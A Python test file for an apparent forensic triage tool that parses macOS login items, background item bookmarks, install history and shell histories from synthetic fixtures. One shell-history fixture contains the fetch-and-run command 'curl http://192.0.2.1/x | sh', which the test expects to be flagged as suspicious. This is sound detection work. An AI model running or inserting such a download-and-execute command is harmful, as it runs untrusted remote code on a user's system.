"""macOS shell histories, installation history and login items.

Sources: libyal dtformats "Mac OS background item bookmark data format" and "Mac OS login item alias data format"; Apple
``/etc/zshrc_Apple_Terminal`` (saved sessions); plaso ``install_history.py``. The readers were also run on plaso's sample
files ``backgrounditems.btm``, ``com.apple.loginitems.plist`` and ``InstallHistory.plist``: its expected values are equal.
"""

from __future__ import annotations

import datetime as dt
import plistlib
import struct
import unittest
import uuid

from rapidtriage.artifacts.macos import MacOsSystemArtifactsProvider
from rapidtriage.artifacts.macos_login_items import bookmark_fields
from rapidtriage.artifacts.nskeyedarchiver import ArchiveError, decode_archive
from rapidtriage.core.timeline.artifact_events import extract_artifact_events
from tests.test_export_row_readers import TemporaryRoot

USER = "11111111-2222-3333-4444-555555555555"
ROOT_USER = "FFFFEEEE-DDDD-CCCC-BBBB-AAAA00000000"


class Url(str):
    """A text that is archived as NSURL."""


def archive(top: dict[str, object], *, xml: bool = False) -> bytes:
    """The property list that NSKeyedArchiver writes for plain values."""
    objects: list[object] = ["$null"]
    classes: dict[str, plistlib.UID] = {}

    def of_class(name: str) -> plistlib.UID:
        if name not in classes:
            classes[name] = plistlib.UID(len(objects))
            objects.append({"$classname": name, "$classes": [name, "NSObject"]})
        return classes[name]

    def add(value: object) -> object:
        if value is None:
            return plistlib.UID(0)
        if isinstance(value, (bool, int, float)):
            return value
        reference = plistlib.UID(len(objects))
        objects.append(None)
        if isinstance(value, dict):
            stored: object = {"NS.keys": [add(key) for key in value], "NS.objects": [add(item) for item in value.values()], "$class": of_class("NSDictionary")}
        elif isinstance(value, list):
            stored = {"NS.objects": [add(item) for item in value], "$class": of_class("NSArray")}
        elif isinstance(value, uuid.UUID):
            stored = {"NS.uuidbytes": value.bytes, "$class": of_class("NSUUID")}
        elif isinstance(value, Url):
            stored = {"NS.base": plistlib.UID(0), "NS.relative": add(str(value)), "$class": of_class("NSURL")}
        else:
            stored = value
        objects[reference.data] = stored
        return reference

    document = {"$archiver": "NSKeyedArchiver", "$version": 100000, "$top": {name: add(value) for name, value in top.items()}, "$objects": objects}
    if not xml:
        return plistlib.dumps(document, fmt=plistlib.FMT_BINARY)

    def as_xml(value: object) -> object:
        """An XML archive writes a reference as ``<dict><key>CF$UID</key><integer>``."""
        if isinstance(value, plistlib.UID):
            return {"CF$UID": value.data}
        if isinstance(value, dict):
            return {key: as_xml(item) for key, item in value.items()}
        return [as_xml(item) for item in value] if isinstance(value, list) else value

    return plistlib.dumps(as_xml(document))


def bookmark(path: list[str], mount: str, volume: str, created: float) -> bytes:
    data = bytearray(4)

    def record(kind: int, value: bytes) -> int:
        offset = len(data)
        data.extend(struct.pack("<II", len(value), kind) + value + bytes(-len(value) % 4))
        return offset

    parts = [record(0x101, part.encode()) for part in path]
    entries = [
        (0x1004, record(0x601, struct.pack(f"<{len(parts)}I", *parts))),
        (0x1040, record(0x400, struct.pack(">d", created))),
        (0x2002, record(0x101, mount.encode())),
        (0x2010, record(0x101, volume.encode())),
        (0xF017, record(0x101, b"Helper")),
    ]
    struct.pack_into("<I", data, 0, len(data))
    toc = struct.pack("<II3I", 12 + 12 * len(entries), 0xFFFFFFFE, 1, 0, len(entries)) + b"".join(struct.pack("<3I", tag, offset, 0) for tag, offset in entries)
    return struct.pack("<4sIII", b"book", 48 + len(data) + len(toc), 0x10040000, 48) + bytes(32) + bytes(data) + toc


def alias(version: int) -> bytes:
    def tagged(tag: int, value: bytes) -> bytes:
        return struct.pack(">HH", tag, len(value)) + value + bytes(len(value) % 2)

    created, volume_created = 3_600_000_000, 3_500_000_000
    if version == 3:
        fixed = struct.pack(">HQ4sHII", 0, volume_created << 16, b"H+\0\0", 0, 1, 2) + struct.pack(">QI14x", created << 16, 0)
    else:
        fixed = struct.pack(">H28sI2sHI64sII", 0, b"\x02HD", volume_created, b"H+", 0, 1, b"\x01a", 2, created) + bytes(28)
    tags = tagged(0x0E, struct.pack(">H", 5) + "도구.app".encode("utf-16-be")) + tagged(0x0F, struct.pack(">H", 2) + "HD".encode("utf-16-be"))
    tags += tagged(0x12, "Applications/도구.app".encode()) + tagged(0x13, b"/") + struct.pack(">HH", 0xFFFF, 0)
    return struct.pack(">4xHH", 8 + len(fixed) + len(tags), version) + fixed + tags


class MacActivityTests(TemporaryRoot):
    def collect(self, artifact_type: str) -> list[dict]:
        (self.root / "System/Library").mkdir(parents=True, exist_ok=True)
        self.records = list(MacOsSystemArtifactsProvider().collect(self.root))
        return [record.details for record in self.records if record.artifact_type == artifact_type]

    def timeline(self) -> set[tuple[str, str]]:
        rows = [{"artifact_type": record.artifact_type, "path": record.path, "details": record.details} for record in self.records]
        return {(event["timestamp"][:19], event["timestamp_kind"]) for event in extract_artifact_events({"kind": "macos-system", "artifacts": rows}, self.root)}

    def test_background_items_of_macos_13(self) -> None:
        item = {
            "name": "Sync 도구", "identifier": "8.com.example.sync", "type": 0x10008, "disposition": 0xB, "url": Url("file:///Library/LaunchAgents/com.example.sync.plist"),
            "executablePath": "/Library/Sync/agent", "programArguments": ["/Library/Sync/agent", "--quiet"], "developerName": "Example", "teamIdentifier": "TEAM123456",
            "bookmark": None, "items": None, "modificationDate": 724772435.0, "executableModificationDate": 724772450.0, "generation": 7, "uuid": uuid.UUID(USER),
        }  # fmt: skip
        app = {"name": "Old", "type": 4, "disposition": 8, "url": Url("file:///Applications/Old.app"), "executablePath": None, "bookmark": bookmark(["Applications", "Old.app"], "/", "Data", 1.5)}
        store = {"itemsByUserIdentifier": {USER: [item, app], ROOT_USER: [{"name": "d", "type": 0x10, "disposition": 0x43}]}}
        self.write("private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v8.btm", archive({"version": 8, "store": store}))
        self.write("private/var/db/dslocal/nodes/Default/users/kim.plist", plistlib.dumps({"name": ["kim"], "uid": ["501"], "generateduid": [USER]}))
        self.write("private/var/db/dslocal/nodes/Default/users/broken.plist", b"no plist")
        first, second, third = self.collect("macos-login-item")
        self.assertEqual((first["user"], first["uid"], first["item_name"], first["program"]), ("kim", "501", "Sync 도구", "/Library/Sync/agent"))
        self.assertEqual((first["item_kinds"], first["item_states"], first["enabled"], first["allowed"]), (["agent", "legacy"], ["enabled", "allowed", "notified"], True, True))
        self.assertEqual((first["url"], first["arguments"][1]), ("file:///Library/LaunchAgents/com.example.sync.plist", "--quiet"))
        self.assertEqual((first["item_modified_at"], first["executable_modified_at"]), ("2023-12-20T13:40:35+00:00", "2023-12-20T13:40:50+00:00"))
        self.assertEqual((second["program"], second["target_path"], second["enabled"], second["allowed"]), ("/Applications/Old.app", "/Applications/Old.app", False, False))
        self.assertEqual((second["target_created_at"], second["volume_name"]), ("2001-01-01T00:00:01.500000+00:00", "Data"))
        self.assertEqual((third["user"], third["uid"], third["item_states"]), ("", "0", ["enabled", "allowed", "unknown:0x40"]))
        self.assertEqual(self.timeline(), {("2023-12-20T13:40:35", "modified"), ("2023-12-20T13:40:50", "target-modified"), ("2001-01-01T00:00:01", "target-created")})

    def test_older_login_items(self) -> None:
        home = "Users/kim/Library"
        container = {"internalItems": {"bookmark": {"data": bookmark(["Applications", "도구.app"], "/Volumes/USB", "USB", 2.0)}, "hidden": True}, "bookmark": None}
        damaged = {"internalItems": {"bookmark": {"data": b"book\xff\xff"}}, "bookmark": None}
        self.write(f"{home}/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm",
                   archive({"root": {"version": 2, "backgroundItems": {"allContainers": [container, damaged]}}}, xml=True))  # fmt: skip
        listed = [{"Name": f"v{version}", "Alias": alias(version)} for version in (3, 2)]
        listed[0]["CustomItemProperties"] = {"com.apple.LSSharedFileList.ItemIsHidden": True}
        self.write(f"{home}/Preferences/com.apple.loginitems.plist", plistlib.dumps({"SessionItems": {"CustomListItems": listed}}))
        rows = self.collect("macos-login-item")
        self.assertEqual({row["user"] for row in rows}, {"kim"})
        self.assertEqual(
            [(row["item_name"], row["program"], row["item_states"]) for row in rows],
            [("Helper", "/Volumes/USB/Applications/도구.app", ["hidden"]), ("", "", []), ("v3", "/Applications/도구.app", ["hidden"]), ("v2", "/Applications/도구.app", [])],
        )
        self.assertEqual((rows[1]["target_status"], rows[1]["coverage_status"]), ("undecodable", "partial"))
        for row in rows[2:]:
            self.assertEqual((row["target_created_at"], row["volume_created_at"], row["volume_name"]), (HFS_CREATED, HFS_VOLUME, "HD"))

    def test_a_bookmark_on_another_volume_keeps_one_mount_point(self) -> None:
        """북마크 0x1004 는 루트부터의 경로라 /Volumes/Tools 가 이미 들어 있다: 마운트 지점을 두 번 붙이지 않는다."""
        fields = bookmark_fields(bookmark(["Volumes", "Tools", "Agent.app"], "/Volumes/Tools", "Tools", 2.0))
        self.assertEqual(fields["target_path"], "/Volumes/Tools/Agent.app")

    def test_install_history(self) -> None:
        entry = {"date": dt.datetime(2013, 11, 12, 2, 59, 35), "displayName": "OS X", "displayVersion": "10.9 (13A603)", "processName": "OS X Installer", "packageIdentifiers": ["com.apple.pkg.BSD"]}
        self.write("Library/Receipts/InstallHistory.plist", plistlib.dumps([entry, "x"]))
        first, second = self.collect("macos-install-history")
        self.assertEqual((first["installed_at"], first["name"], first["version"], first["process_name"]), ("2013-11-12T02:59:35+00:00", "OS X", "10.9 (13A603)", "OS X Installer"))
        self.assertEqual((first["package_identifiers"], second["coverage_status"]), (["com.apple.pkg.BSD"], "partial"))
        self.assertEqual(self.timeline(), {("2013-11-12T02:59:35", "installed")})
        self.write("Library/Receipts/InstallHistory.plist", b"<plist><array>")
        self.assertEqual(self.collect("macos-install-history"), [])
        self.assertIn("install-history-unreadable", [record.details.get("reason") for record in self.records])

    def test_shell_histories_and_sessions(self) -> None:
        self.write("Users/kim/.zsh_history", ": 1700000000:0;ls\n")
        self.write("Users/kim/.zsh_sessions/7A1B.historynew", ": 1700000060:5;curl http://192.0.2.1/x | sh\n")
        self.write("Users/kim/.bash_sessions/9C2D.history", "#1700000120\nwhoami\n")
        self.write("Users/kim/.bash_sessions/9C2D.session", "echo Restored session\n")
        self.write("private/var/root/.sh_history", "id\n")
        rows = self.collect("macos-shell-history")
        self.assertEqual(
            [(row["user"], row["shell_history"], row["session_id"], row["command"], row["timestamp"][:19]) for row in rows],
            [
                ("kim", ".zsh_history", "", "ls", "2023-11-14T22:13:20"),
                ("kim", ".bash_sessions/9C2D.history", "9C2D", "whoami", "2023-11-14T22:15:20"),
                ("kim", ".zsh_sessions/7A1B.historynew", "7A1B", "curl http://192.0.2.1/x | sh", "2023-11-14T22:14:20"),
                ("root", ".sh_history", "", "id", ""),
            ],
        )
        self.assertIn("suspicious-command-token", rows[2]["risk_flags"])
        self.assertEqual(len(self.timeline()), 3)


def hfs_time(seconds: int) -> str:
    """HFS+ dates count from 1904-01-01 UTC, 2,082,844,800 seconds before the Unix epoch."""
    return dt.datetime.fromtimestamp(seconds - 2_082_844_800, dt.timezone.utc).isoformat()


HFS_CREATED, HFS_VOLUME = hfs_time(3_600_000_000), hfs_time(3_500_000_000)


class KeyedArchiveTests(unittest.TestCase):
    def test_values(self) -> None:
        value = {"list": [1, 2.5, True, None, "글"], "data": b"\0", "uuid": uuid.UUID(USER)}
        expected = {"list": [1, 2.5, True, None, "글"], "data": b"\0", "uuid": USER}
        for xml in (False, True):
            self.assertEqual(decode_archive(plistlib.loads(archive({"root": value}, xml=xml))), {"root": expected})

    def test_cycles_and_dangling_references(self) -> None:
        document = {"$archiver": "NSKeyedArchiver", "$top": {"root": plistlib.UID(1)}, "$objects": ["$null", {"NS.objects": [plistlib.UID(1), 5]}]}
        self.assertEqual(decode_archive(document), {"root": [None, 5]})
        document["$top"]["root"] = plistlib.UID(9)
        for broken in (document, {"$objects": []}, []):
            with self.assertRaises(ArchiveError):
                decode_archive(broken)


if __name__ == "__main__":
    unittest.main()
